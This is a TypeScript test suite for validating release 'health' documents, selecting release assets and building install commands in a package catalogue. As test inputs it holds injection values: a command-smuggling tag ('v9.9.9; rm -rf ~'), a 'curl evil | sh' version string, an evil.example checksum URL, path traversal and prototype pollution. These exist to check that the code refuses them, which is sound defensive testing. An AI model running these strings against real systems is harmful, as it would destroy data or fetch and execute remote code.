import { describe, expect, test } from 'bun:test'
import { syncRepo, type Manifest } from '../scripts/sync-health'
import { createHash } from 'node:crypto'
import { HEALTH_ASSET, healthAssetUrl, linksFor, MAX_HEALTH_BYTES, parseHealth, parseHealthBytes, percent, selectRelease } from '../src/lib/health-contract'
import { archiveTargets, installCommand, installOneLiner } from '../src/lib/data/install'
import { PACKAGES, TARGETS } from '../src/lib/data/packages'
import { benchmarkRows, formatCoverage, formatMicros, lowest, statusLabel, targetLabel, toneOf, testedNeoc, resolveRelease, testedWith, verifyPackages } from '../src/lib/health-view'

const REPO = 'flying-dice/neoc-vnd-serde-json'
const COMMIT = '00c68ca838259b4818fd30df526f6d0c47de881d'
const FP = 'a'.repeat(64)
const expected = { repository: REPO, version: 'v0.3.2' }

const platform = (units = [300, 302], features = [228, 302]) => ({
	coverage: { units: { covered: units[0], total: units[1] }, features: { covered: features[0], total: features[1] } },
	timings: { decode_large: 5316.747, decode_small: 48.1345 },
	fingerprint: FP,
})
const ci = (over: Record<string, unknown> = {}) => ({
	run_id: 48291635777,
	run_number: 4,
	attempt: 2,
	commit: COMMIT,
	status: 'failure',
	date: '2026-12-09T11:27:57Z',
	runtime: '0.3.2',
	jobs: { 'one NeoC version': 'success', 'kit (linux/amd64)': 'failure' },
	platforms: { amd64: platform(), arm64: platform([302, 302]) },
	...over,
})
const doc = (over: Record<string, unknown> = {}): Record<string, unknown> => ({
	schema: 1,
	repository: REPO,
	version: 'v0.3.2',
	commit: COMMIT,
	release_run_id: 9001,
	release_run_attempt: 1,
	packages: [
		{ target: 'x86_64-unknown-linux-gnu', archive: 'neoc-serde_json-0.3.2-x86_64-unknown-linux-gnu.tar.gz', checksum: 'neoc-serde_json-0.3.2-x86_64-unknown-linux-gnu.tar.gz.sha256' },
		{ target: 'aarch64-apple-darwin', archive: 'neoc-serde_json-0.3.2-aarch64-apple-darwin.tar.gz', checksum: 'neoc-serde_json-0.3.2-aarch64-apple-darwin.tar.gz.sha256' },
	],
	ci: ci(),
	...over,
})
const refused = (d: unknown, e = expected) => {
	const r = parseHealth(d, e)
	expect(r.ok).toBe(false)
	return r.ok ? '' : r.reason
}

test('a full document parses into a normalised report', () => {
	const r = parseHealth(doc(), expected)
	if (!r.ok) throw new Error(r.reason)
	expect(r.value.version).toBe('v0.3.2')
	expect(r.value.packages).toHaveLength(2)
	expect(r.value.ci?.platforms.map((p) => p.arch)).toEqual(['amd64', 'arm64'])
	expect(r.value.ci?.platforms[0]?.timings.map((t) => t.operation)).toEqual(['decode_large', 'decode_small'])
	expect(r.value.ci?.jobs).toHaveLength(2)
})

test('ci: null is a valid release with no CI snapshot; an absent ci is not', () => {
	const r = parseHealth(doc({ ci: null }), expected)
	expect(r.ok && r.value.ci).toBeNull()
	const { ci: _drop, ...without } = doc()
	expect(refused(without)).toContain('ci is missing')
})

test('a platform with no coverage or timings is allowed, with none shown', () => {
	const r = parseHealth(doc({ ci: ci({ platforms: { amd64: { fingerprint: FP, timings: {} } } }) }), expected)
	if (!r.ok) throw new Error(r.reason)
	expect(r.value.ci?.platforms[0]).toMatchObject({ units: null, features: null, timings: [] })
})

test('another repository’s document, or another version’s, is refused', () => {
	expect(refused(doc({ repository: 'flying-dice/neoc-vnd-aws' }))).toContain('repository')
	expect(refused(doc({ repository: 'someone-else/neoc-vnd-serde-json' }))).toContain('repository')
	expect(refused(doc({ version: 'v0.3.1' }))).toContain('release tag')
	expect(parseHealth(doc({ version: 'v0.3.1' }), { repository: REPO }).ok).toBe(true)
})

test('only schema 1 and plain vX.Y.Z versions', () => {
	expect(refused(doc({ schema: 2 }))).toContain('schema')
	expect(refused(doc({ schema: '1' }))).toContain('schema')
	for (const version of ['0.3.2', 'v0.3', 'v0.3.2-rc.1', 'v01.3.2', 'V0.3.2', 'v0.3.2+b', ' v0.3.2']) {
		expect(refused(doc({ version }), { repository: REPO })).toContain('version')
	}
})

test('commit must be 40 lower-case hex', () => {
	for (const commit of [COMMIT.toUpperCase(), COMMIT.slice(1), `${COMMIT}0`, 'main', 7]) {
		expect(refused(doc({ commit, ci: null }))).toContain('commit')
	}
})

test('run ids and attempts are positive safe integers', () => {
	for (const bad of [0, -1, 1.5, '9', null, Number.MAX_SAFE_INTEGER + 1]) {
		expect(refused(doc({ release_run_id: bad }))).toContain('release run')
		expect(refused(doc({ release_run_attempt: bad }))).toContain('release run')
		expect(refused(doc({ ci: ci({ run_id: bad }) }))).toContain('ci run numbers')
		expect(refused(doc({ ci: ci({ run_number: bad }) }))).toContain('ci run numbers')
		expect(refused(doc({ ci: ci({ attempt: bad }) }))).toContain('ci run numbers')
	}
	expect(parseHealth(doc({ release_run_id: Number.MAX_SAFE_INTEGER }), expected).ok).toBe(true)
})

test('the CI snapshot must be for the release commit', () => {
	expect(refused(doc({ ci: ci({ commit: 'f'.repeat(40) }) }))).toContain('ci commit')
	expect(refused(doc({ ci: ci({ commit: undefined }) }))).toContain('ci commit')
})

test('incomplete or invalid packages are refused', () => {
	const good = (doc().packages as Record<string, string>[])[0]!
	const bads: unknown[] = [
		undefined,
		[],
		{},
		[null],
		[{ ...good, target: 'linux' }],
		[{ ...good, target: 'x86_64-unknown-linux-gnu/../x' }],
		[{ ...good, archive: '../neoc-a.tar.gz' }],
		[{ ...good, archive: 'neoc-a.zip' }],
		[{ ...good, archive: 'a.tar.gz' }],
		[{ ...good, archive: 'neoc-a/b.tar.gz' }],
		[{ ...good, checksum: 'neoc-a.tar.gz' }],
		[{ ...good, checksum: 'https://evil.example/neoc-a.tar.gz.sha256' }],
		[{ target: good.target, archive: good.archive }],
		[good, good],
		[good, { ...good, target: 'aarch64-apple-darwin' }],
		Array.from({ length: 17 }, (_, i) => ({ ...good, target: `x${i}-unknown-linux-gnu`, archive: `neoc-${i}.tar.gz`, checksum: `neoc-${i}.tar.gz.sha256` })),
	]
	for (const packages of bads) expect(parseHealth(doc({ packages }), expected).ok).toBe(false)
})

test('invalid CI values refuse the whole document', () => {
	const bads: Record<string, unknown>[] = [
		{ status: 'Failure!' },
		{ status: 3 },
		{ date: 'yesterday' },
		{ date: '2026-13-45T00:00:00Z' },
		{ runtime: '' },
		{ runtime: '0.3.2\n' },
		{ jobs: [] },
		{ jobs: { a: 'x y' } },
		{ jobs: { 'bad\nname': 'success' } },
		{ jobs: Object.fromEntries(Array.from({ length: 65 }, (_, i) => [`j${i}`, 'success'])) },
		{ platforms: null },
		{ platforms: { 'amd 64': platform() } },
		{ platforms: { amd64: 'x' } },
		{ platforms: { amd64: { coverage: { units: { covered: 5, total: 4 } } } } },
		{ platforms: { amd64: { coverage: { units: { covered: -1, total: 4 } } } } },
		{ platforms: { amd64: { coverage: { units: { covered: 1.5, total: 4 } } } } },
		{ platforms: { amd64: { coverage: { features: 'all' } } } },
		{ platforms: { amd64: { timings: { decode: 'fast' } } } },
		{ platforms: { amd64: { timings: { decode: -1 } } } },
		{ platforms: { amd64: { timings: { 'de code': 1 } } } },
		{ platforms: { amd64: { fingerprint: 'abc' } } },
	]
	for (const over of bads) expect(parseHealth(doc({ ci: ci(over) }), expected).ok).toBe(false)
	for (const bad of ['x', 1, [], undefined]) expect(parseHealth(doc({ ci: bad }), expected).ok).toBe(false)
})

test('non-objects, arrays and poisoned keys do not parse', () => {
	for (const d of [null, 'x', 1, [], undefined]) expect(parseHealth(d, expected).ok).toBe(false)
	const poisoned = JSON.parse(`{"__proto__":{"schema":1}}`)
	expect(parseHealth(poisoned, expected).ok).toBe(false)
})

test('the document is parsed from strict UTF-8 JSON of bounded size', () => {
	const enc = (s: string) => new TextEncoder().encode(s)
	expect(parseHealthBytes(enc(JSON.stringify(doc())), expected).ok).toBe(true)
	expect(parseHealthBytes(enc('{'), expected).ok).toBe(false)
	expect(parseHealthBytes(new Uint8Array([0x7b, 0xff, 0x7d]), expected).ok).toBe(false)
	expect(parseHealthBytes(new Uint8Array(0), expected).ok).toBe(false)
	expect(parseHealthBytes(new Uint8Array(MAX_HEALTH_BYTES + 1), expected).ok).toBe(false)
})

// ---- release selection ----

const sha = (s: string) => createHash('sha256').update(s).digest('hex')
const asset = (over: Record<string, unknown> = {}) => ({
	name: HEALTH_ASSET,
	state: 'uploaded',
	content_type: 'application/json',
	size: 1234,
	digest: `sha256:${sha('x')}`,
	...over,
})
const release = (over: Record<string, unknown> = {}, assets: unknown[] = [asset()]) => ({
	tag_name: 'v0.3.2',
	draft: false,
	prerelease: false,
	assets: [{ name: 'neoc-serde_json-0.3.2-x86_64-unknown-linux-gnu.tar.gz', state: 'uploaded', size: 5 }, ...assets],
	...over,
})

test('a regular release with one good asset is selected, with the API’s size and digest', () => {
	expect(selectRelease(release())).toEqual({
		tag: 'v0.3.2',
		asset: { size: 1234, sha256: sha('x') },
		assets: ['neoc-serde_json-0.3.2-x86_64-unknown-linux-gnu.tar.gz', HEALTH_ASSET],
	})
})

test('no release, a stray rolling prerelease, a draft or a bad tag selects nothing', () => {
	expect(selectRelease(null)).toBeNull()
	expect(selectRelease({ message: 'Not Found' })).toBeNull()
	expect(selectRelease(release({ tag_name: 'ci-metrics', prerelease: true }))).toBeNull()
	expect(selectRelease(release({ prerelease: true }))).toBeNull()
	expect(selectRelease(release({ draft: true }))).toBeNull()
	expect(selectRelease(release({ prerelease: undefined }))).toBeNull()
	for (const tag_name of ['0.3.2', 'v0.3.2-rc.1', 'latest', 'v0.3', '../v0.3.2']) expect(selectRelease(release({ tag_name }))).toBeNull()
	expect(selectRelease(release({ assets: undefined }))).toBeNull()
})

test('a release with a missing, duplicate or off-contract asset selects nothing', () => {
	expect(selectRelease(release({}, []))).toBeNull()
	expect(selectRelease(release({}, [asset(), asset()]))).toBeNull()
	const bad: Record<string, unknown>[] = [
		{ name: 'neoc-health-v1.json.sig' },
		{ name: 'NEOC-HEALTH-V1.JSON' },
		{ state: 'open' },
		{ state: undefined },
		{ content_type: 'application/octet-stream' },
		{ content_type: 'application/json; charset=utf-8' },
		{ content_type: 'image/svg+xml' },
		{ size: 0 },
		{ size: '10' },
		{ size: MAX_HEALTH_BYTES + 1 },
		{ digest: null },
		{ digest: `sha256:${sha('x').toUpperCase()}` },
		{ digest: 'sha1:abc' },
	]
	for (const over of bad) expect(selectRelease(release({}, [asset(over)]))).toBeNull()
})

test('end to end on a synthetic release: API digest matches the bytes, the document matches the tag', () => {
	const bytes = new TextEncoder().encode(JSON.stringify(doc()))
	const rel = selectRelease(release({}, [asset({ size: bytes.length, digest: `sha256:${createHash('sha256').update(bytes).digest('hex')}` })]))!
	expect(rel.asset.size).toBe(bytes.length)
	expect(createHash('sha256').update(bytes).digest('hex')).toBe(rel.asset.sha256)
	const parsed = parseHealthBytes(bytes, { repository: REPO, version: rel.tag })
	expect(parsed.ok).toBe(true)
	// the same bytes under a different latest tag are some other release's document
	expect(parseHealthBytes(bytes, { repository: REPO, version: 'v0.3.3' }).ok).toBe(false)
})

// ---- links ----

test('every link is rebuilt from the validated repository, tag and names', () => {
	const r = parseHealth(doc(), expected)
	if (!r.ok) throw new Error(r.reason)
	const l = linksFor(r.value)!
	const base = `https://github.com/${REPO}`
	expect(l.release).toBe(`${base}/releases/tag/v0.3.2`)
	expect(l.releaseRun).toBe(`${base}/actions/runs/9001/attempts/1`)
	expect(l.ciRun).toBe(`${base}/actions/runs/48291635777/attempts/2`)
	expect(l.commit).toBe(`${base}/commit/${COMMIT}`)
	expect(l.json).toBe(`${base}/releases/download/v0.3.2/neoc-health-v1.json`)
	expect(l.packages[0]).toEqual({
		target: 'x86_64-unknown-linux-gnu',
		archive: `${base}/releases/download/v0.3.2/neoc-serde_json-0.3.2-x86_64-unknown-linux-gnu.tar.gz`,
		checksum: `${base}/releases/download/v0.3.2/neoc-serde_json-0.3.2-x86_64-unknown-linux-gnu.tar.gz.sha256`,
	})
	const none = parseHealth(doc({ ci: null }), expected)
	expect(none.ok && linksFor(none.value)?.ciRun).toBeNull()
})

test('the download URL is canonical or nothing', () => {
	expect(healthAssetUrl('flying-dice', 'neoc-vnd-aws', 'v1.2.3')).toBe('https://github.com/flying-dice/neoc-vnd-aws/releases/download/v1.2.3/neoc-health-v1.json')
	expect(healthAssetUrl('flying-dice', 'a/b', 'v1.2.3')).toBeNull()
	expect(healthAssetUrl('flying dice', 'a', 'v1.2.3')).toBeNull()
	expect(healthAssetUrl('flying-dice', 'a', 'v1.2.3/../x')).toBeNull()
	expect(healthAssetUrl('flying-dice', 'a', 'ci-metrics')).toBeNull()
})

// ---- display helpers ----

test('coverage rounds down and the weakest architecture leads', () => {
	expect(percent({ covered: 998, total: 1000 })).toBe(99)
	expect(percent({ covered: 0, total: 0 })).toBeNull()
	expect(percent(null)).toBeNull()
	expect(formatCoverage({ covered: 300, total: 302 })).toBe('300 / 302 · 99%')
	expect(formatCoverage(null)).toBe('not reported')
	expect(lowest([{ covered: 302, total: 302 }, { covered: 228, total: 302 }, null])?.percent).toBe(75)
	expect(lowest([null])).toBeNull()
})

test('status, target and time formatting', () => {
	expect([toneOf('success'), toneOf('failure'), toneOf('timed_out'), toneOf('cancelled')]).toEqual(['ok', 'bad', 'bad', 'neutral'])
	expect(statusLabel('timed_out')).toBe('timed out')
	expect(targetLabel('aarch64-apple-darwin')).toBe('macOS arm64')
	expect(targetLabel('riscv64gc-unknown-linux-gnu')).toBe('riscv64gc-unknown-linux-gnu')
	expect(formatMicros(48.1345)).toBe('48.1 µs')
	expect(formatMicros(5316.747)).toBe('5.32 ms')
	expect(formatMicros(2_500_000)).toBe('2.50 s')
})

// ---- tested versions, package pairs, charts ----

test('abi accepts the published neoc release string and rejects control characters and oversize values', () => {
	const published = 'neoc-module/1 luau/740 mlua/0.12.2'
	const abiOf = (abi: unknown) => {
		const r = parseHealth(doc({ neoc: '0.3.3', abi }), expected)
		return r.ok ? r.value.abi : 'rejected'
	}
	expect(abiOf(published)).toBe(published)
	expect(abiOf('neoc-module/1\nluau/740')).toBeNull()
	expect(abiOf('neoc-module/1\tluau/740')).toBeNull()
	expect(abiOf(' neoc-module/1')).toBeNull()
	expect(abiOf('a  b')).toBeNull()
	expect(abiOf('x/'.repeat(65))).toBeNull()
	// neoc itself stays strict
	const neoc = parseHealth(doc({ neoc: 'neoc/1 x' }), expected)
	expect(neoc.ok && neoc.value.neoc).toBeNull()
})

test('neoc, abi and spec are shown when readable and null when absent or malformed', () => {
	const full = parseHealth(doc({ neoc: '0.3.2', abi: 3, spec: 'unpacked-1' }), expected)
	expect(full.ok && [full.value.neoc, full.value.abi, full.value.spec]).toEqual(['0.3.2', '3', 'unpacked-1'])
	const old = parseHealth(doc(), expected)
	expect(old.ok && [old.value.neoc, old.value.abi, old.value.spec]).toEqual([null, null, null])
	const bad = parseHealth(doc({ neoc: 'a b\n', abi: -1, spec: { x: 1 } }), expected)
	expect(bad.ok && [bad.value.neoc, bad.value.abi, bad.value.spec]).toEqual([null, null, null])
})

test('the producer envelope sends spec as a boolean: true is Passed, false is Skipped, absent is null', () => {
	const pass = parseHealth(doc({ neoc: '0.3.2', abi: 3, spec: true }), expected)
	expect(pass.ok && pass.value.spec).toBe('Passed')
	const skip = parseHealth(doc({ neoc: '0.3.2', abi: 3, spec: false }), expected)
	expect(skip.ok && skip.value.spec).toBe('Skipped')
	const absent = parseHealth(doc({ neoc: '0.3.2', abi: 3 }), expected)
	expect(absent.ok && absent.value.spec).toBeNull()
	const nul = parseHealth(doc({ spec: null }), expected)
	expect(nul.ok && nul.value.spec).toBeNull()
	// strings stay bounded: an over-long label is not shown
	const long = parseHealth(doc({ spec: 'x'.repeat(65) }), expected)
	expect(long.ok && long.value.spec).toBeNull()
})

const serde = PACKAGES.find((p) => p.library === 'serde_json')!
const report = () => {
	const r = parseHealth(doc(), expected)
	if (!r.ok) throw new Error(r.reason)
	return r.value
}
const names = ['x86_64-unknown-linux-gnu', 'aarch64-apple-darwin'].flatMap((t) => [`neoc-serde_json-0.3.2-${t}.tar.gz`, `neoc-serde_json-0.3.2-${t}.tar.gz.sha256`])

test('package pairs must match the curated names and exist on the release', () => {
	expect(verifyPackages(report(), serde).ok).toBe(true)
	expect(verifyPackages(report(), serde, names).ok).toBe(true)
	expect(verifyPackages(report(), serde, names.slice(0, 3)).ok).toBe(false)
	expect(verifyPackages(report(), serde, names.filter((n) => !n.endsWith('.sha256'))).ok).toBe(false)
	const other = { ...report(), packages: [{ target: 'x86_64-unknown-linux-gnu', archive: 'neoc-aws-0.3.2-x86_64-unknown-linux-gnu.tar.gz', checksum: 'neoc-aws-0.3.2-x86_64-unknown-linux-gnu.tar.gz.sha256' }] }
	expect(verifyPackages(other, serde).ok).toBe(false)
	expect(verifyPackages({ ...report(), version: 'v0.3.3' }, serde).ok).toBe(false)
	expect(verifyPackages({ ...report(), packages: [{ target: 'riscv64gc-unknown-linux-gnu', archive: 'neoc-serde_json-0.3.2-riscv64gc-unknown-linux-gnu.tar.gz', checksum: 'neoc-serde_json-0.3.2-riscv64gc-unknown-linux-gnu.tar.gz.sha256' }] }, serde).ok).toBe(false)
})

test('install targets are exactly the archive+checksum pairs on the release', () => {
	expect(archiveTargets('serde_json', '0.3.2', names)).toEqual(['linux-x64', 'macos-arm64'])
	// a lone archive, or a lone checksum, is not an installable pair
	expect(archiveTargets('serde_json', '0.3.2', names.slice(0, 3))).toEqual(['linux-x64'])
	expect(archiveTargets('serde_json', '0.3.2', [names[0]!, names[3]!])).toEqual([])
	expect(archiveTargets('serde_json', '0.3.3', names)).toEqual([])
	expect(archiveTargets('serde_json', '0.3.2', [])).toEqual([])
})

test('historical Intel Mac assets stay valid in the catalogue but are never offered by neoc install', () => {
	// the shared target list still knows the Intel Mac triple, so a published record with one validates
	expect(TARGETS.map((t) => t.id)).toContain('macos-x64')
	expect(TARGETS.find((t) => t.id === 'macos-x64')!.triple).toBe('x86_64-apple-darwin')
	// neoc install never offers it: the one-liner carries no --target for an Intel Mac target
	expect(installOneLiner(serde, 'macos-x64', '0.4.0')).toBe('neoc install flying-dice/neoc-vnd-serde-json@v0.4.0')
	// the curated entries still build for it, so a strict sync accepts the published Intel archives
	const hyper = PACKAGES.find((p) => p.library === 'hyper')!
	const simd = PACKAGES.find((p) => p.library === 'simd_json')!
	expect(hyper.targets).toContain('macos-x64')
	expect(simd.targets).toContain('macos-x64')
	// and the installable targets still carry neoc's own --target names
	expect(TARGETS.filter((t) => t.target !== null).map((t) => t.target)).toEqual(['linux_x64', 'linux_arm64', 'macos_arm64'])
})

test('benchmark bars are normalised per operation, with real durations kept', () => {
	const r = report()
	const [amd64, arm64] = r.ci!.platforms
	const rows = benchmarkRows([
		{ ...amd64!, timings: [{ operation: 'a', micros: 100 }, { operation: 'b', micros: 4 }] },
		{ ...arm64!, timings: [{ operation: 'a', micros: 50 }, { operation: 'c', micros: 0 }] },
	])
	expect(rows.map((x) => x.operation)).toEqual(['a', 'b', 'c'])
	expect(rows[0]!.bars.map((b) => [b.micros, b.width])).toEqual([[100, 100], [50, 50]])
	expect(rows[1]!.bars.map((b) => [b.micros, b.width])).toEqual([[4, 100], [null, null]])
	expect(rows[2]!.bars.map((b) => [b.micros, b.width])).toEqual([[null, null], [0, 0]])
	expect(benchmarkRows([{ ...amd64!, timings: [{ operation: 'tiny', micros: 1 }, { operation: 'huge', micros: 1_000_000 }] }]).map((x) => x.bars[0]!.width)).toEqual([100, 100])
	expect(benchmarkRows([])).toEqual([])
})

test('the browser-smoke fixture is historical test data that satisfies the contract', async () => {
	const fixture = JSON.parse(await Bun.file(new URL('./fixtures/health-manifest.json', import.meta.url)).text()) as { repos: Record<string, { tag: string; report: unknown }> }
	for (const [repo, { tag, report }] of Object.entries(fixture.repos)) {
		const entry = PACKAGES.find((p) => p.repo === repo)!
		expect(entry).toBeDefined()
		const stored = report as Parameters<typeof verifyPackages>[0] & { repository: string; version: string }
		expect([stored.repository, stored.version]).toEqual([`flying-dice/${repo}`, tag])
		expect(verifyPackages(stored, entry).ok).toBe(true)
	}
})

test('the tested neoc replaces the curated floor only for the release shown', () => {
	const r = { version: 'v0.3.2', neoc: '0.3.3' }
	expect(testedNeoc(r, '0.3.2')).toBe('0.3.3')
	expect(testedNeoc(r, '0.3.1')).toBeNull()
	expect(testedNeoc(r, null)).toBeNull()
	expect(testedNeoc({ version: 'v0.3.2', neoc: null }, '0.3.2')).toBeNull()
	expect(testedNeoc(null, '0.3.2')).toBeNull()
})

// --- release precedence: live stable tag, else verified synced report, else curated ---------

const syncedReport = (version = 'v0.3.2', neoc = '0.3.2') => ({
	version,
	neoc,
	packages: ['x86_64-unknown-linux-gnu', 'aarch64-apple-darwin'].map((t) => {
		const archive = `neoc-serde_json-${version.slice(1)}-${t}.tar.gz`
		return { target: t, archive, checksum: `${archive}.sha256` }
	}),
})
const liveRelease = (tag: string, targets: string[] = ['x86_64-unknown-linux-gnu']) => ({
	tag,
	url: `https://github.com/flying-dice/neoc-vnd-serde-json/releases/tag/${tag}`,
	assets: targets.flatMap((t) => {
		const a = `neoc-serde_json-${tag.slice(1)}-${t}.tar.gz`
		return [{ name: a }, { name: `${a}.sha256` }]
	}),
})

test('offline, a verified report gives a real version, targets and install link', () => {
	const r = resolveRelease(serde, null, syncedReport())
	expect(r.source).toBe('report')
	expect(r.version).toBe('0.3.2')
	expect(r.targets).toEqual(['linux-x64', 'macos-arm64'])
	expect(r.tested).toBe('0.3.2')
	expect(r.url).toBe('https://github.com/flying-dice/neoc-vnd-serde-json/releases/tag/v0.3.2')
	const cmd = installCommand(serde, 'linux-x64', r.version!)
	// the module is built against neoc 0.3.3, whose CLI has no neoc install, so the snippet is the manual fetch
	expect(cmd).not.toContain('neoc install')
	expect(cmd).toContain('https://github.com/flying-dice/neoc-vnd-serde-json/releases/download/v0.3.2')
	expect(cmd).toContain('neoc-serde_json-0.3.2-x86_64-unknown-linux-gnu.tar.gz')
	// a target the report has no pair for is not offered
	expect(r.targets).not.toContain('linux-arm64')
	expect(r.targets).not.toContain('macos-x64')
})

test('a current live release supersedes the report, and its own assets decide the targets', () => {
	const r = resolveRelease(serde, liveRelease('v0.4.0'), syncedReport())
	expect(r.source).toBe('live')
	expect(r.version).toBe('0.4.0')
	expect(r.targets).toEqual(['linux-x64'])
	expect(r.url).toContain('/tag/v0.4.0')
	// the report is for another release, so its neoc is not claimed for this one
	expect(r.tested).toBeNull()
	expect(resolveRelease(serde, liveRelease('v0.3.2'), syncedReport()).tested).toBe('0.3.2')
})

test('an untrusted live tag falls through; with nothing at all the fallback is honest', () => {
	expect(resolveRelease(serde, liveRelease('v0.4.0-rc1'), syncedReport()).source).toBe('report')
	const none = resolveRelease(serde, null, null)
	expect(none).toEqual({ source: 'none', version: null, url: null, targets: null, tested: null })
	const curated = resolveRelease({ ...serde, releasedVersion: '0.1.0' }, null, null)
	expect(curated.source).toBe('curated')
	expect(curated.version).toBe('0.1.0')
	expect(curated.targets).toBeNull()
})

test('a cached live release older than the compiled report never hides it; the same tag uses the live assets', () => {
	// the six-hour cache still holds v0.3.1, the build already synced v0.3.2
	const stale = resolveRelease(serde, liveRelease('v0.3.1'), syncedReport('v0.3.2'))
	expect(stale.source).toBe('report')
	expect(stale.version).toBe('0.3.2')
	// numeric, not lexical: 0.10.0 is newer than 0.9.0
	expect(resolveRelease(serde, liveRelease('v0.10.0'), syncedReport('v0.9.0')).source).toBe('live')
	expect(resolveRelease(serde, liveRelease('v0.9.0'), syncedReport('v0.10.0')).source).toBe('report')
	// same tag: the actual asset list wins over the report's pairs
	const same = resolveRelease(serde, liveRelease('v0.3.2'), syncedReport('v0.3.2'))
	expect(same.source).toBe('live')
	expect(same.targets).toEqual(['linux-x64'])
	// an invalid live tag never downgrades or wins
	expect(resolveRelease(serde, liveRelease('v9.9.9; rm -rf ~'), syncedReport()).version).toBe('0.3.2')
})

test('the curated version is no evidence of archives and is never interpolated unless it is a plain tag', () => {
	const hyper = PACKAGES.find((p) => p.library === 'hyper')!
	const tagged = resolveRelease({ ...hyper, releasedVersion: '0.1.0' }, null, null)
	expect(tagged.source).toBe('curated')
	expect(tagged.targets).toBeNull() // the panel offers no targets and no command for this
	const bad = resolveRelease({ ...hyper, releasedVersion: '1.0.0"; curl evil | sh; "' }, null, null)
	expect(bad).toEqual({ source: 'none', version: null, url: null, targets: null, tested: null })
})

test('the managed one-liner carries the neoc target name, and appears only when the neoc CLI has it', () => {
	// every installable target's --target value is the name neoc's Target enum accepts
	expect(installOneLiner(serde, 'linux-x64', '0.4.0')).toBe('neoc install flying-dice/neoc-vnd-serde-json@v0.4.0 --target linux_x64')
	expect(installOneLiner(serde, 'linux-arm64', '0.4.0')).toContain('--target linux_arm64')
	expect(installOneLiner(serde, 'macos-arm64', '0.4.0')).toContain('--target macos_arm64')
	// the gate is the neoc the module is built against, not the module's own version:
	// the curated neoc is 0.3.3, so every catalogue entry takes the manual fetch
	expect(installCommand(serde, 'linux-x64', '0.3.3')).not.toContain('neoc install')
	expect(installCommand({ ...serde, neoc: '0.4.0-alpha.1' }, 'linux-x64', '0.3.3')).not.toContain('neoc install')
	expect(installCommand({ ...serde, neoc: '0.4.0' }, 'linux-x64', '0.3.3')).toBe('neoc install flying-dice/neoc-vnd-serde-json@v0.3.3 --target linux_x64')
	for (const p of PACKAGES) expect(installCommand(p, 'linux-x64', '0.1.0')).not.toContain('neoc install')
})

// --- sync fast path: same tag and digest, but the uploaded assets changed ------------------------

describe('sync-health same-tag fast path', () => {
	const DIGEST = 'b'.repeat(64)
	const repo = serde.repo
	const archives = syncedReport().packages.flatMap((p) => [p.archive, p.checksum])
	const releaseJson = (assets: string[]) => ({
		tag_name: 'v0.3.2',
		draft: false,
		prerelease: false,
		assets: [
			{ name: HEALTH_ASSET, state: 'uploaded', content_type: 'application/json', size: 1234, digest: `sha256:${DIGEST}` },
			...assets.map((name) => ({ name, state: 'uploaded', content_type: 'application/gzip', size: 1, digest: `sha256:${DIGEST}` })),
		],
	})
	const manifest = (): Manifest => ({
		version: 2,
		checked: {},
		repos: { [repo]: { tag: 'v0.3.2', sha256: DIGEST, report: { ...syncedReport(), repository: `flying-dice/${repo}` } as never } },
	})
	const withFetch = async <T>(impl: typeof fetch, fn: () => Promise<T>): Promise<T> => {
		const real = globalThis.fetch
		globalThis.fetch = impl
		try {
			return await fn()
		} finally {
			globalThis.fetch = real
		}
	}
	const json = (body: unknown) => (async () => new Response(JSON.stringify(body))) as unknown as typeof fetch

	test('all pairs still uploaded: unchanged and kept', async () => {
		const m = manifest()
		expect(await withFetch(json(releaseJson(archives)), () => syncRepo(repo, m))).toBe('unchanged')
		expect(m.repos[repo]).toBeDefined()
	})

	test('a confirmed missing asset drops the report', async () => {
		const m = manifest()
		const missing = archives.filter((n) => !n.includes('aarch64-apple-darwin.tar.gz.sha256'))
		expect(await withFetch(json(releaseJson(missing)), () => syncRepo(repo, m))).toBe('removed')
		expect(m.repos[repo]).toBeUndefined()
	})

	test('a network failure keeps the cached report', async () => {
		const m = manifest()
		const down = (async () => {
			throw new Error('offline')
		}) as unknown as typeof fetch
		expect(await withFetch(down, () => syncRepo(repo, m))).toBe('kept-after-error')
		expect(m.repos[repo]).toBeDefined()
	})
})

test('the health banner follows the resolved tag: a stale cached release is not "latest", a newer live one is', () => {
	const tagOf = (live: ReturnType<typeof liveRelease> | null, v: string) => {
		const r = resolveRelease(serde, live, syncedReport(v))
		return r.version ? `v${r.version}` : null
	}
	// cached live v0.3.1, report v0.3.2: no "latest is v0.3.1" claim, banner condition is false
	expect(tagOf(liveRelease('v0.3.1'), 'v0.3.2')).toBe('v0.3.2')
	// report genuinely older than the live release: the banner stays
	const latest = tagOf(liveRelease('v0.4.0'), 'v0.3.2')
	expect(latest).toBe('v0.4.0')
	expect(latest !== 'v0.3.2').toBe(true)
})

test('tested-with rows drop a runtime equal to the neoc and keep a different one', () => {
	const base = { neoc: '0.3.2', abi: '1', spec: 'neoc-package-1' }
	expect(testedWith({ ...base, ci: { runtime: '0.3.2' } }).map(([k]) => k)).toEqual(['neoc', 'ABI', 'Spec'])
	expect(testedWith({ ...base, ci: { runtime: '0.3.3' } })).toContainEqual(['Runtime', '0.3.3'])
	expect(testedWith({ neoc: null, abi: null, spec: null, ci: null })).toEqual([])
})
